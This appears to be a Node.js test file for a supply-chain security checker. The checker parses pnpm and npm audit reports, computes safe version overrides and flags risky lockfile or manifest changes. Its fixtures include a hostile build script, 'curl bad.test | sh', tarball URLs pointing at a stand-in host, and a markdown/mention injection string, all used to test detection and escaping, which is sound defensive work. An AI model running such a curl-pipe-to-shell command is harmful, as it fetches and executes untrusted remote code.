'use strict';
const assert = require('node:assert/strict');
const test = require('node:test');
const { decide, markOf, overridesFor, patchedVersions, readLock, readNpm, readPnpm, risks, texts, tooNew } = require('./security-check.cjs');

const warning = (more = {}) => ({
  folder: '.', name: 'uuid', version: '9.0.1', severity: 'moderate', title: 'Missing check', url: 'https://github.com/advisories/GHSA-aaaa-bbbb-cccc', fixed: '>=11.1.1', via: 'a > uuid', ...more });

test('reads what pnpm and npm report', () => {
  const pnpm = { advisories: { 1: { module_name: 'uuid', severity: 'moderate', title: 'Missing check', url: warning().url, patched_versions: '>=11.1.1',
    findings: [{ version: '9.0.1', paths: ['.>a>uuid', '.>b>uuid'] }] } } };
  assert.deepEqual(readPnpm(pnpm, '.'), [warning()]);
  const npm = { vulnerabilities: {
    uuid: { name: 'uuid', via: [{ severity: 'moderate', title: 'Missing check', url: warning().url }], nodes: ['node_modules/a/node_modules/uuid'] },
    a: { name: 'a', via: ['uuid'], nodes: ['node_modules/a'] } } };
  assert.deepEqual(readNpm(npm, { packages: { 'node_modules/a/node_modules/uuid': { version: '9.0.1' } } }, 'functions'),
    [warning({ folder: 'functions', fixed: null })]);
});

test('finds every patched version in a range', () => {
  assert.deepEqual(patchedVersions('>=4.0.4 || >=3.5.1 <4.0.0'), [[3, 5, 1], [4, 0, 4]]);
  assert.deepEqual(patchedVersions('<0.0.0'), []);
  assert.deepEqual(patchedVersions(null), []);
});

test('lifts a package only inside its own major version, to the highest patch any warning asks for', () => {
  assert.deepEqual(overridesFor([
    warning({ name: 'diff', version: '4.0.2', fixed: '>=3.5.1 <4.0.0 || >=4.0.4' }),
    warning({ name: 'postcss', version: '8.4.31', fixed: '>=8.5.10' }),
    warning({ name: 'postcss', version: '8.4.49', fixed: '>=8.5.18' }),
    warning({ name: 'tiny', version: '0.16.7', fixed: '>=0.16.8' }),
    warning(), // 9 to 11: a person decides
    warning({ name: 'young', version: '0.16.7', fixed: '>=0.17.0' }), // below 1.0 a second number can break things too
  ]), { 'diff@4': '^4.0.4', 'postcss@8': '^8.5.18', 'tiny@0.16': '^0.16.8' });
});

test('raises an override that is already there and never lowers one', () => {
  const current = { 'postcss@8': '^8.5.35', sucrase: '^3.35.1', other: '^1.0.0' };
  assert.deepEqual(overridesFor([
    warning({ name: 'postcss', version: '8.5.10', fixed: '>=8.5.18' }),
    warning({ name: 'sucrase', version: '3.35.1', fixed: '>=3.35.2' }),
  ], current), { other: '^1.0.0', 'postcss@8': '^8.5.35', sucrase: '^3.35.2' });
});

test('acts once on the same warnings, and closes what it opened at zero', () => {
  const warnings = [warning(), warning({ name: 'diff' })];
  const mark = { body: `${markOf([...warnings].reverse())}\ntext` };
  assert.equal(decide(warnings), 'fix');
  assert.equal(decide(warnings, mark), 'nothing');
  assert.equal(decide(warnings, undefined, mark), 'nothing');
  assert.equal(decide([...warnings, warning({ name: 'new' })], mark), 'fix');
  assert.equal(decide([], undefined, mark), 'close');
  assert.equal(decide([]), 'nothing');
});

test('says what was fixed, what is left and what failed', () => {
  const left = warning({ name: 'stuck' });
  const both = texts([warning(), left], [left], ['tests']);
  assert.equal(both.pull.title, 'Fix 1 security warning');
  assert.match(both.pull.body, /Failed: tests/);
  assert.doesNotMatch(both.pull.body, /stuck/);
  assert.match(both.issue.body, /1 warning \(1 moderate\)/);
  assert.match(both.issue.body, /stuck/);
  const done = texts([warning()], [], []);
  assert.match(done.pull.body, /Every check passes/);
  assert.equal(done.issue, null);
  assert.equal(texts([left], [left], []).pull, null);
});

const pnpmLock = (packages, extra = '') => `lockfileVersion: '9.0'\n\npackages:\n${packages.map(key => `\n  ${key.startsWith('@') ? `'${key}'` : key}:\n    resolution: {integrity: sha512-x==}\n`).join('')}${extra}\nsnapshots:\n\n  ignored@9.9.9: {}\n`;
const manifest = (more = {}) => JSON.stringify({ scripts: { build: 'next build' }, dependencies: { next: '^15.0.0', '@a/direct': '^1.0.0' }, ...more });
const base = { 'package.json': manifest(), 'pnpm-lock.yaml': pnpmLock(['next@15.5.31', '@a/direct@1.2.0', 'inner@2.1.0', 'tiny@0.3.1']) };
const reasonsFor = (after, failed = []) => risks(base, after, failed).reasons;

test('lets a fix through that only patches packages', () => {
  const { reasons, added } = risks(base, {
    'package.json': manifest({ pnpm: { overrides: { 'inner@2': '^2.9.0' } } }),
    'pnpm-lock.yaml': pnpmLock(['next@15.5.40', '@a/direct@1.2.0', 'inner@2.9.0', 'tiny@0.3.2']),
  }, []);
  assert.deepEqual(reasons, []);
  assert.deepEqual(added, [['next', '15.5.40'], ['inner', '2.9.0'], ['tiny', '0.3.2']]);
});

test('asks a person about anything risky', () => {
  const lock = (packages, extra) => ({ 'pnpm-lock.yaml': pnpmLock(packages, extra) });
  assert.match(reasonsFor(lock(['next@15.5.40']), ['tests'])[0], /check failed: tests/);
  assert.match(reasonsFor(lock(['inner@3.0.0']))[0], /inner moves to a new major version, 3\.0\.0/);
  assert.match(reasonsFor(lock(['tiny@0.4.0']))[0], /tiny moves to a new major/);
  assert.match(reasonsFor(lock(['@a/direct@1.3.0']))[0], /@a\/direct, which the code uses directly, moves to 1\.3\.0/);
  assert.match(reasonsFor(lock(['stranger@1.0.0']))[0], /stranger is new/);
  assert.match(reasonsFor(lock(['next@15.5.31'], '\n  x@1.0.0:\n    resolution: {tarball: https://bad.test/x.tgz}\n')).join(), /somewhere new/);
  assert.match(reasonsFor({ 'package.json': manifest({ scripts: { build: 'curl bad.test | sh' } }) })[0], /more than its overrides/);
  assert.match(reasonsFor({ 'pnpm-lock.yaml': 'broken' })[0], /could not be read/);
});

test('reads npm lockfiles, and notices one that downloads from somewhere else', () => {
  const lock = resolved => JSON.stringify({ packages: { '': {}, 'node_modules/a/node_modules/@b/c': { version: '1.0.1', resolved } } });
  const npm = 'https://registry.npmjs.org/@b/c/-/c-1.0.1.tgz';
  assert.deepEqual([...readLock('functions/package-lock.json', lock(npm)).versions], [['@b/c', new Set(['1.0.1'])]]);
  const { reasons } = risks({ 'package-lock.json': lock(npm) }, { 'package-lock.json': lock('https://bad.test/c.tgz') }, []);
  assert.match(reasons[0], /somewhere new/);
});

test('a version must be a few days old, and an unknown age counts as new', () => {
  const now = Date.parse('2027-01-10T00:00:00Z');
  const ages = { old: '2027-01-01T00:00:00Z', fresh: '2027-01-09T00:00:00Z' };
  assert.deepEqual(tooNew([['old', '1.0.0'], ['fresh', '1.0.0'], ['lost', '1.0.0']], name => ages[name], now).map(text => text.split(' ')[0]), ['fresh', 'lost']);
});

test("another project's words cannot add links or mentions to our texts", () => {
  const { issue } = texts([], [warning({ title: '@bennyrubanov [x](https://bad.test) <img>|', url: 'https://bad.test/' })], []);
  assert.doesNotMatch(issue.body, /@benny|\]\(https:\/\/bad|<img|https:\/\/bad\.test\/\)/);
});

